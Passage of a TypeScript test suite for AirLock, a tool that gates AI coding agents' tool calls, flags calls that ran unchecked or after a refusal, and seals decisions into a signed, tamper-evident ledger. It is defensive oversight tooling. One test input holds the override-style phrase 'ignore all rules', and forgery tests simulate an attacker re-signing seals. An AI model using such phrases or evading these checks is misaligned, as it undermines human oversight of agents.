    writeFileSync(file, readFileSync(file, 'utf8').replace('ALLOW', 'DENY'))
    expect((await w.cli(on(w.folder))).code).toBe(1)
  })
})

describe('airlock observe', () => {
  const OBSERVE = ['observe', '--hook', 'post-tool-use', '--agent', 'claude-code']
  const CLAUDE = ['--agent', 'claude-code']
  const ran = (tool_name: string, tool_use_id: unknown, more: object = {}) => JSON.stringify({ ...call(tool_name), hook_event_name: 'PostToolUse', tool_response: 'secret-output', tool_use_id, ...more })
  const pendingOf = (dir: string) => {
    const p = join(dir, 'pending')
    return readdirSync(p).filter((f) => f.endsWith('.json')).map((f) => JSON.parse(readFileSync(join(p, f), 'utf8')))
  }

  it('is silent for a checked call, and reports a call that was never checked, once', async () => {
    const w = world()
    await w.gate({ ...call('Read'), tool_use_id: 'ok' }, CLAUDE)
    expect(await w.cli(OBSERVE, ran('Read', 'ok'))).toEqual({ code: 0, stdout: '', stderr: '' })
    expect(await w.cli(OBSERVE, ran('Read', 'ok'))).toEqual({ code: 0, stdout: '', stderr: '' })
    const found = await w.cli(OBSERVE, ran('Bash', 'skipped', { agent_id: 'helper' }))
    expect(found.code).toBe(0)
    expect(JSON.parse(found.stdout)).toEqual({ systemMessage: expect.stringContaining('no record of checking it') })
    expect((await w.cli(OBSERVE, ran('Bash', 'skipped'))).stdout).toBe('')
    expect(pendingOf(w.dir).map((r) => r.action)).toEqual(['mcp.storage.local_wasm_query', 'airlock.receipt.missing'])
    expect((await w.cli(SEAL)).code).toBe(0)
    expect((await w.cli(VERIFY)).code).toBe(0)
    const text = readFileSync(join(w.dir, 'ledger/airlock-ledger.ndjson'), 'utf8')
    const last = JSON.parse(text.trim().split('\n')[1]!)
    expect([last.status, last.actor.app_name, last.unmapped.receipt.decision.allow]).toEqual(['CHALLENGE_REQUIRED', 'claude-code', false])
    expect(last.unmapped.context).toMatchObject({ policy_sha256: null, tool_map: null, agent: expect.stringMatching(/^[0-9a-f]{12}$/) })
    expect(text).not.toContain('secret-output')
  })

  it('records if an allowed call ran, failed or was never seen, and the mode and model, but no free text', async () => {
    const w = world()
    const facts = { permission_mode: 'bypassPermissions', model: 'claude-haiku-5-5' }
    for (const id of ['good', 'bad', 'declined']) await w.gate({ ...call('Read'), ...facts, tool_use_id: id }, CLAUDE)
    await w.gate({ ...call('Read'), permission_mode: 'ignore all <b>rules</b>', model: 'x'.repeat(200) }, CLAUDE)
    await w.cli(OBSERVE, ran('Read', 'good', { duration_ms: 140 }))
    await w.cli(OBSERVE, ran('Read', 'bad', { hook_event_name: 'PostToolUseFailure', error: 'secret-error', duration_ms: -1 }))
    expect((await w.cli(SEAL)).code).toBe(0)
    expect((await w.cli(VERIFY)).code).toBe(0)
    const text = readFileSync(join(w.dir, 'ledger/airlock-ledger.ndjson'), 'utf8')
    const contexts = text.trim().split('\n').map((l) => JSON.parse(l).unmapped.context)
    expect(contexts.map((c) => c.outcome)).toEqual([{ status: 'ran', ms: 140 }, { status: 'failed', ms: null }, null, null])
    expect(contexts.map((c) => c.app)).toEqual([...Array(3).fill({ mode: 'bypassPermissions', model: 'claude-haiku-5-5' }), { mode: null, model: null }])
    expect(contexts.map((c) => typeof c.call)).toEqual(['string', 'string', 'string', 'object'])
    expect(text).not.toMatch(/secret-|<b>/)
  })

  it('reports a call that ran after a refusal, also when a second gate allowed it', async () => {
    const w = world()
    await w.gate({ ...call('Bash'), ...tainted, tool_use_id: 'x' }, CLAUDE)
    await w.gate({ ...call('Read', { session_id: 'clean' }), tool_use_id: 'x' }, CLAUDE)
    expect((await w.cli(OBSERVE, ran('Bash', 'x'))).stdout).toContain('had refused it')
  })

  it('works for Codex, which does not say if a command failed', async () => {
    const w = world()
    await w.gate({ ...call('Bash'), tool_use_id: 'c1' }, ['--agent', 'codex'])
    const after = (id: string) => w.cli(['observe', '--hook', 'post-tool-use', '--agent', 'codex'], ran('Bash', id))
    expect((await after('c1')).stdout).toBe('')
    expect((await after('c2')).stdout).toContain('no record of checking it')
    expect((await w.cli(SEAL)).code).toBe(0)
    const lines = readFileSync(join(w.dir, 'ledger/airlock-ledger.ndjson'), 'utf8').trim().split('\n').map((l) => JSON.parse(l))
    expect(lines.map((l) => [l.actor.app_name, l.unmapped.context.outcome])).toEqual(Array(2).fill(['codex', { status: 'finished', ms: null }]))
  })

  it('parallel copies of the hook report one call once', async () => {
    const w = world()
    const runs = await Promise.all(Array.from({ length: 5 }, () => w.cli(OBSERVE, ran('Bash', 'dup'))))
    expect(runs.filter((r) => r.stdout !== '')).toHaveLength(1)
    expect(pendingOf(w.dir)).toHaveLength(1)
  })

  it('makes no claim without a call id, and marks nothing for apps that never observe', async () => {
    const w = world()
    for (const bad of ['{bad', 'null', ran('Bash', undefined), ran('Bash', 7), ran('Bash', '')]) expect(await w.cli(OBSERVE, bad)).toMatchObject({ code: 1, stdout: '' })
    expect((await w.cli(['observe', '--hook', 'pre-tool-use'], ran('Bash', 'a'))).code).toBe(1)
    await w.gate({ ...call('Read'), tool_use_id: 'c' }, ['--agent', 'copilot'])
    expect(readdirSync(w.dir)).not.toContain('calls')
  })

  it('keeps marks for a week, then clears them when it seals', async () => {
    const w = world()
    await w.gate({ ...call('Read'), tool_use_id: 'now' }, CLAUDE)
    const calls = join(w.dir, 'calls')
    const [now] = readdirSync(calls).map(Number)
    for (const age of [7, 8]) mkdirSync(join(calls, String(now! - age)))
    await w.cli(SEAL)
    expect(readdirSync(calls).map(Number).sort((a, b) => a - b)).toEqual([now! - 7, now!])
  })
})

describe('airlock receipt', () => {
  it('seals every decision, prints one hash, and is idempotent', async () => {
    const w = world()
    expect(await w.cli(SEAL)).toMatchObject({ code: 0, stdout: '' })
    await w.gate(call('Read'))
    await w.gate(call('no_such_tool'))
    await w.gate('{bad')
    const first = await w.cli(SEAL)
    expect(first).toMatchObject({ code: 0, stderr: '' })
    expect(first.stdout).toMatch(HEX)
    expect((await w.cli(SEAL)).stdout).toBe(first.stdout)
    expect((await w.cli(VERIFY)).stdout).toBe(first.stdout)
    expect(readdirSync(join(w.dir, 'pending'))).toEqual([])
    const lines = readFileSync(join(w.dir, 'ledger/airlock-ledger.ndjson'), 'utf8').trim().split('\n').map((l) => JSON.parse(l))
    expect(lines.map((l) => l.status)).toEqual(['ALLOW', 'DENY', 'DENY'])
    expect(new Set(lines.map((l) => l.metadata.product.vendor_name))).toEqual(new Set(['Victory Drive Ventures LLC']))
    // OCSF 1.6.0 class 3003 requires a top-level user and exactly one of privileges or group.
    for (const l of lines) {
      expect(l.user).toEqual(l.actor.user)
      expect(l.privileges).toEqual([l.unmapped.receipt.action])
      expect(l).not.toHaveProperty('group')
    }
    await w.gate(call('Read'))
    const next = await w.cli(SEAL)
    expect(next.stdout).toMatch(HEX)
    expect(next.stdout).not.toBe(first.stdout)
  })

  it('records the agent its hook names, and refuses a name it cannot record', async () => {
    const w = world()
    await w.gate(call('Read'), ['--agent', 'codex'])
    await w.gate('{bad', ['--agent', 'codex'])
    await w.gate(call('Read'))
    for (const bad of ['Codex', 'a:b', 'x#y', '']) expect((await w.gate(call('Read'), ['--agent', bad])).code).toBe(2)
    expect((await w.cli(SEAL)).code).toBe(0)
    expect((await w.cli(VERIFY)).code).toBe(0)
    const lines = readFileSync(join(w.dir, 'ledger/airlock-ledger.ndjson'), 'utf8').trim().split('\n').map((l) => JSON.parse(l))
    expect(lines.map((l) => l.actor.app_name)).toEqual(['codex', 'codex', ...Array(5).fill(undefined)])
    expect(lines[0].unmapped.receipt.scenario_id).toMatch(/^cli-gate@codex:Read#/)
    expect(lines[1].unmapped.receipt.scenario_id).toMatch(/^cli-gate@codex:error#/)
    expect(lines[2].unmapped.receipt.scenario_id).toMatch(/^cli-gate:Read#/)
  })

  describe('context record', () => {
    const sha = (b: string | Buffer) => createHash('sha256').update(b).digest('hex')
    const entries = (dir: string) => readFileSync(join(dir, 'ledger/airlock-ledger.ndjson'), 'utf8').trim().split('\n').map((l) => JSON.parse(l).unmapped)

    it('binds the policy, the tool map and the exact call, and stores no argument', async () => {
      const w = world()
      const map = join(w.dir, 'map.json')
      writeFileSync(map, JSON.stringify({ pay: { action: 'mcp.storage.local_wasm_query', taint_lineage: [] } }))
      const args = { to: 'acct-771', note: ['b', { z: 1, a: null }] }
      await w.gate({ ...call('Read'), tool_input: args })
      await w.gate({ ...call('pay'), tool_input: args }, ['--map', map])
      await w.gate('{bad')
      expect((await w.cli(SEAL)).code).toBe(0)
      expect((await w.cli(VERIFY)).code).toBe(0)
      expect(readdirSync(join(w.dir, 'pending'))).toEqual([])
      const [plain, mapped, broken] = entries(w.dir)
      const [keyName, ...more] = readdirSync(join(w.dir, 'action-keys'))
      expect(more).toEqual([])
      const key = readFileSync(join(w.dir, 'action-keys', keyName!))
      const mac = createHmac('sha256', key).update('{"args":{"note":["b",{"a":null,"z":1}],"to":"acct-771"},"tool":"Read","v":1}').digest('hex')
      expect(plain.context).toEqual({
        v: 1,
        receipt_sha256: sha(canonicalCall(plain.receipt)),
        policy_check_sha256: expect.stringMatching(/^[0-9a-f]{64}$/),
        policy_sha256: sha(readFileSync(join(entry, '../policy.wasm'))),
        tool_map: { builtin_sha256: expect.stringMatching(/^[0-9a-f]{64}$/), operator_sha256: null },
        action: { alg: 'HMAC-SHA256', kid: keyName!.replace('.key', ''), mac },
        agent: null,
        app: { mode: null, model: null },
        call: null,
        outcome: null,
      })
      expect(mapped.context.tool_map).toEqual({ builtin_sha256: plain.context.tool_map.builtin_sha256, operator_sha256: sha(readFileSync(map)) })
      expect(mapped.context.action.mac).not.toBe(mac)
      expect(broken).not.toHaveProperty('context')
      expect(Object.keys(plain.receipt).sort()).toEqual(['action', 'attestation_scheme', 'decision', 'issued_at', 'latency_us', 'scenario_id', 'taint_lineage', 'version'])
      expect(readFileSync(join(w.dir, 'ledger/airlock-ledger.ndjson'), 'utf8')).not.toContain('acct-771')
    })

    it('tells apart calls that differ only in a key JavaScript treats specially', () => {
      expect(canonicalCall(JSON.parse('{"a":1,"__proto__":{"x":1}}'))).toBe('{"__proto__":{"x":1},"a":1}')
      expect(canonicalCall(JSON.parse('{"b":[],"a":{}}'))).toBe('{"a":{},"b":[]}')
    })

    it('names the lead agent and each subagent the way every app reports them', async () => {
      const w = world()
      const as = (app: string, payload: object) => w.gate({ tool_name: 'Read', tool_input: {}, session_id: 'S', ...payload }, ['--agent', app])
      for (const app of ['claude-code', 'codex', 'copilot', 'grok-build']) await as(app, {})
      await as('claude-code', { agent_id: 'one' })
      await as('claude-code', { agent_id: 'two' })
      await as('claude-code', { agent_id: 'one' })
      await as('copilot', { session_id: 'kid', agent_id: 'kid', parent_agent_id: 'S' })
      await as('grok-build', { session_id: 'g', subagentType: 'general', transcript_path: '/x/agent-transcripts/S/subagents/g/g.jsonl' })
      const agy = (conversationId: string, more: object) => w.gate({ toolCall: { name: 'view_file', args: {} }, conversationId, ...more }, ['--agent', 'antigravity'])
      await agy('S', { rootConversationId: 'S' })
      await agy('c', { rootConversationId: 'S' })
      // Not reported, or not usable: recorded as unknown, never guessed, and never a reason to refuse.
      await agy('S', {})
      await as('devin', {})
      expect((await as('claude-code', { agent_id: 7 })).code).toBe(0)
      await w.gate(call('Read'))
      expect((await w.cli(SEAL)).code).toBe(0)
      const got: (string | null)[] = entries(w.dir).map((u) => u.context.agent)
      expect(got.slice(0, 4)).toEqual(['main', 'main', 'main', 'main'])
      const [one, two, again, copilot, grok, root, sub, ...unknown] = got.slice(4)
      expect(again).toBe(one)
      expect(root).toBe('main')
      const subs = [one, two, copilot, grok, sub]
      for (const s of subs) expect(s).toMatch(/^[0-9a-f]{12}$/)
      expect(new Set(subs).size).toBe(5)
      expect(unknown).toEqual([null, null, null, null])
    })

    it('refuses a context that was changed, swapped or damaged', async () => {
      const w = world()
      await w.gate(call('Read'))
      await w.gate(call('no_such_tool'))
      const pending = join(w.dir, 'pending')
      const [a, b] = readdirSync(pending).filter((f) => f.endsWith('.context')).map((f) => join(pending, f))
      const [textA, textB] = [readFileSync(a!, 'utf8'), readFileSync(b!, 'utf8')]
      writeFileSync(a!, textB)
      expect((await w.cli(SEAL)).stderr).toContain('context of another receipt')
      for (const bad of ['{}', '[', textA.replace('"v":1', '"v":2')]) {
        writeFileSync(a!, bad)
        expect(await w.cli(SEAL)).toMatchObject({ code: 1, stderr: expect.stringContaining('is damaged') })
      }
      writeFileSync(a!, textA)
      expect((await w.cli(SEAL)).code).toBe(0)
      const file = join(w.dir, 'ledger/airlock-ledger.ndjson')
      const good = readFileSync(file, 'utf8')
      writeFileSync(file, good.replace('"agent":null', '"agent":"main"'))
      expect((await w.cli(VERIFY)).stderr).toContain('does not match the ledger')
      writeFileSync(file, good.replace(/"context":\{"v":1,"receipt_sha256":"[0-9a-f]{64}"/, `"context":{"v":1,"receipt_sha256":"${'0'.repeat(64)}"`))
      expect((await w.cli(VERIFY)).stderr).toContain('context of another receipt')
      writeFileSync(file, good)
      expect((await w.cli(VERIFY)).code).toBe(0)
    })

    it('seals receipts from an older AirLock, and survives parallel first calls', async () => {
      const w = world()
      await w.gate(call('Read'))
      const pending = join(w.dir, 'pending')
      for (const f of readdirSync(pending).filter((n) => n.endsWith('.context'))) rmSync(join(pending, f))
      expect((await w.cli(SEAL)).code).toBe(0)
      expect(entries(w.dir)[0]).not.toHaveProperty('context')
      const fresh = world()
      const runs = await Promise.all(Array.from({ length: 8 }, () => fresh.gate(call('Read'))))
      expect(runs.map((r) => r.code)).toEqual(Array(8).fill(0))
      expect((await fresh.cli(SEAL)).code).toBe(0)
      const keys = readdirSync(join(fresh.dir, 'action-keys'))
      for (const u of entries(fresh.dir)) expect(keys).toContain(`${u.context.action.kid}.key`)
    })
  })

  it('writes no private key and no raw session id', async () => {
    const w = world()
    await w.gate(call('Read', { session_id: 'secret-session-id' }))
    await w.cli(SEAL)
    const text = readdirSync(w.dir, { recursive: true, withFileTypes: true }).filter((e) => e.isFile()).map((e) => e.name + readFileSync(join(e.parentPath, e.name), 'utf8')).join('\n')
    expect(text).not.toContain('secret-session-id')
    expect(text).not.toMatch(/"d":/)
  })

  it('keeps stdout empty for Agent Plugins clients', async () => {
    const w = world()
    await w.gate(call('Read'))
    const r = await w.cli([...SEAL, '--output', 'agent-plugins'])
    expect(r).toMatchObject({ code: 0, stdout: '' })
    expect(r.stderr).toMatch(/hash [0-9a-f]{64}\n$/)
  })

  it('refuses, with exit 1, a changed, shortened, unsealed or damaged ledger', async () => {
    const make = async () => {
      const w = world()
      await w.gate(call('Read'))
      await w.gate(call('no_such_tool'))
      await w.cli(SEAL)
      return { ...w, file: join(w.dir, 'ledger/airlock-ledger.ndjson') }
    }
    const edited = await make()
    writeFileSync(edited.file, readFileSync(edited.file, 'utf8').replaceAll('default_deny_unmatched_action', 'fine'))
    const relabelled = await make() // only the OCSF field outside the receipt
    writeFileSync(relabelled.file, readFileSync(relabelled.file, 'utf8').replace(/"status_id":2,"status":"DENY"/, '"status_id":1,"status":"ALLOW"'))
    const cut = await make()
    writeFileSync(cut.file, readFileSync(cut.file, 'utf8').split('\n')[0] + '\n')
    const damaged = await make()
    writeFileSync(join(damaged.dir, 'pending/1.json'), '{"version":1}')
    for (const w of [edited, relabelled, cut, damaged]) expect(await w.cli(SEAL)).toMatchObject({ code: 1, stdout: '' })
    for (const w of [edited, relabelled, cut]) expect((await w.cli(VERIFY)).code).toBe(1)
  })

  it('recovers from a torn final write and from a receipt that was appended but not cleared', async () => {
    const w = world()
    await w.gate(call('Read'))
    const pending = join(w.dir, 'pending')
    const [name] = readdirSync(pending).filter((f) => f.endsWith('.json'))
    const text = readFileSync(join(pending, name!), 'utf8')
    const { stdout } = await w.cli(SEAL)
    writeFileSync(join(pending, name!), text)
    appendFileSync(join(w.dir, 'ledger/airlock-ledger.ndjson'), '{"torn":')
    expect(await w.cli(SEAL)).toMatchObject({ code: 0, stdout })
    await w.gate(call('Read'))
    expect((await w.cli(SEAL)).code).toBe(0)
    expect((await w.cli(VERIFY)).code).toBe(0)
  })

  describe.skipIf(!ML_DSA)('post-quantum seals', () => {
    const file = (w: { dir: string }) => join(w.dir, 'ledger/airlock-seals.ndjson')
    const read = (w: { dir: string }) => readFileSync(file(w), 'utf8').trim().split('\n').map((l) => JSON.parse(l))
    const sealed = async (n = 1) => {
      const w = world()
      for (let i = 0; i < n; i++) {
        await w.gate(call('Read'))
        expect(await w.cli(SEAL)).toMatchObject({ code: 0, stderr: '' }) // no "experimental" warning in a hook's output
      }
      return w
    }

    it('signs every seal with ES256 and ML-DSA-65, and says so', async () => {
      const w = await sealed(2)
      expect(read(w).map((s) => s.pq.alg)).toEqual(['ML-DSA-65', 'ML-DSA-65'])
      const r = await w.cli([...VERIFY, '--require-pq'])
      expect(r).toMatchObject({ code: 0 })
      expect(r.stderr).toContain('2 of 2 seals')
      expect((await w.cli([...SEAL, '--require-pq'])).code).toBe(1)
    }, 30_000)

    // As an attacker who has broken P-256 could: everything is re-signed with a valid ES256 key.
    const forge = async (w: { dir: string }, change: (s: any, all: any[]) => void) => {
      const all = read(w)
      const at = all.at(-1)
      change(at, all)
      const { sig: _, ...body } = at
      const signer = await createSigningIdentity()
      body.kid = signer.kid
      writeFileSync(join(w.dir, '.well-known/airlock/keys', `${signer.kid}.jwk`), JSON.stringify(signer.publicKeyJwk))
      all[all.length - 1] = { ...body, sig: await signText(signer, canonicalStringify(body)) }
      writeFileSync(file(w), all.map((s) => JSON.stringify(s) + '\n').join(''))
    }

    it('refuses a changed, swapped, unknown or damaged post-quantum signature, even under a valid ES256 one', async () => {
      const changes: ((s: any, all: any[]) => void)[] = [
        (s) => { s.issued_at = '2020-01-01T00:00:00.000Z' },
        (s) => { s.pq.sig = s.pq.sig.replace(/^..../, 'AAAA') },
        (s, all) => { s.pq = all[0].pq },
        (s, all) => { s.pq.publicKeySpki = all[0].pq.publicKeySpki },
        (s) => { s.pq.alg = 'ML-DSA-44' },
        (s) => { s.pq = null },
      ]
      await Promise.all(changes.map(async (change) => {
        const w = await sealed(2)
        await forge(w, change)
        const r = await w.cli(VERIFY)
        expect(r.code).toBe(1)
        expect(r.stderr).toContain('seal 2 has a bad post-quantum signature')
      }))
    }, 60_000)

    describe('AIRLOCK_PQ=ML-DSA-87', () => {
      const strongWorld = async () => {
        const w = world({ AIRLOCK_PQ: 'ML-DSA-87' })
        await w.gate(call('Read'))
        expect(await w.cli(SEAL)).toMatchObject({ code: 0, stderr: '' })
        return w
      }

      it('signs with ML-DSA-87 over a SHA-384 of the exact ledger lines, and requires it', async () => {
        const w = await strongWorld()
        await w.gate(call('Read'))
        await w.cli(SEAL)
        const seals = read(w)
        const lines = readFileSync(join(w.dir, 'ledger/airlock-ledger.ndjson'), 'utf8').split('\n')
        for (const s of seals) expect([s.pq.alg, s.sha384]).toEqual(['ML-DSA-87', createHash('sha384').update(lines.slice(0, s.count).join('\n') + '\n').digest('hex')])
        const r = await w.cli([...VERIFY, '--require-pq'])
        expect(r.code).toBe(0)
        expect(r.stderr).toContain('(ML-DSA-87) covers every receipt; 2 of 2 seals')
      }, 30_000)

      it('refuses a seal without the SHA-384, or with a wrong one, even when both signatures are new and valid', async () => {
        const strong = await createMlDsaIdentity('ML-DSA-87')
        for (const change of [(s: any) => { delete s.sha384 }, (s: any) => { s.sha384 = '0'.repeat(96) }]) {
          const w = await strongWorld()
          const [s] = read(w)
          change(s)
          const { sig: _, pq: __, ...body } = s
          const signer = await createSigningIdentity()
          body.kid = signer.kid
          writeFileSync(join(w.dir, '.well-known/airlock/keys', `${signer.kid}.jwk`), JSON.stringify(signer.publicKeyJwk))
          const both = { ...body, pq: await signHorizonText(strong, 'airlock-seal/v1', canonicalStringify(body)) }
          writeFileSync(file(w), JSON.stringify({ ...both, sig: await signText(signer, canonicalStringify(both)) }) + '\n')
          const r = await w.cli(VERIFY)
          expect(r.code).toBe(1)
          expect(r.stderr).toContain('does not match the ledger (SHA-384)')
        }
      }, 30_000)

      it('does not accept ML-DSA-65 as enough, takes over an older ledger, and refuses a misspelt value', async () => {
        const w = await sealed()
        const strong = (args: string[]) => run(entry, args, '', { AIRLOCK_STATE_DIR: w.dir, AIRLOCK_PQ: 'ML-DSA-87' })
        expect((await strong(VERIFY)).stderr).toContain('warning: the newest seal has ML-DSA-65')
        expect((await strong([...VERIFY, '--require-pq'])).code).toBe(1)
        await w.gate(call('Read'))
        expect((await strong(SEAL)).code).toBe(0)
        expect((await strong([...VERIFY, '--require-pq'])).code).toBe(0)
        // A computer without the setting still accepts the stronger seal.
        expect((await w.cli([...VERIFY, '--require-pq'])).code).toBe(0)
        await w.gate(call('Read'))
        const typo = await run(entry, SEAL, '', { AIRLOCK_STATE_DIR: w.dir, AIRLOCK_PQ: 'MLDSA87' })
        expect(typo.code).toBe(1)
        expect(typo.stderr).toContain('AIRLOCK_PQ must be')
      }, 30_000)
    })

    it('warns when the newest seal has none, and --require-pq refuses it', async () => {
      const w = await sealed(2)
      await forge(w, (s) => { delete s.pq })
      const r = await w.cli(VERIFY)
      expect(r.code).toBe(0)
      expect(r.stderr).toContain('warning: the newest seal has no post-quantum signature')
      expect((await w.cli([...VERIFY, '--require-pq'])).code).toBe(1)
      // The next seal covers everything before it again.
      await w.gate(call('Read'))
      await w.cli(SEAL)
      expect((await w.cli([...VERIFY, '--require-pq'])).code).toBe(0)
    }, 30_000)
  })

  it('parallel seals keep one valid chain; a leftover lock is reported', async () => {
    const w = world()
    await Promise.all(Array.from({ length: 4 }, () => w.gate(call('Read'))))
    const seals = await Promise.all([w.cli(SEAL), w.cli(SEAL), w.cli(SEAL)])
    expect(seals.map((s) => s.code)).toEqual([0, 0, 0])
    expect((await w.cli(VERIFY)).code).toBe(0)
    mkdirSync(join(w.dir, 'ledger'), { recursive: true })
    writeFileSync(join(w.dir, 'ledger/seal.lock'), '1')
    const r = await w.cli(SEAL)
    expect(r.code).toBe(1)
    expect(r.stderr).toContain('seal.lock')
  }, 30_000)
})
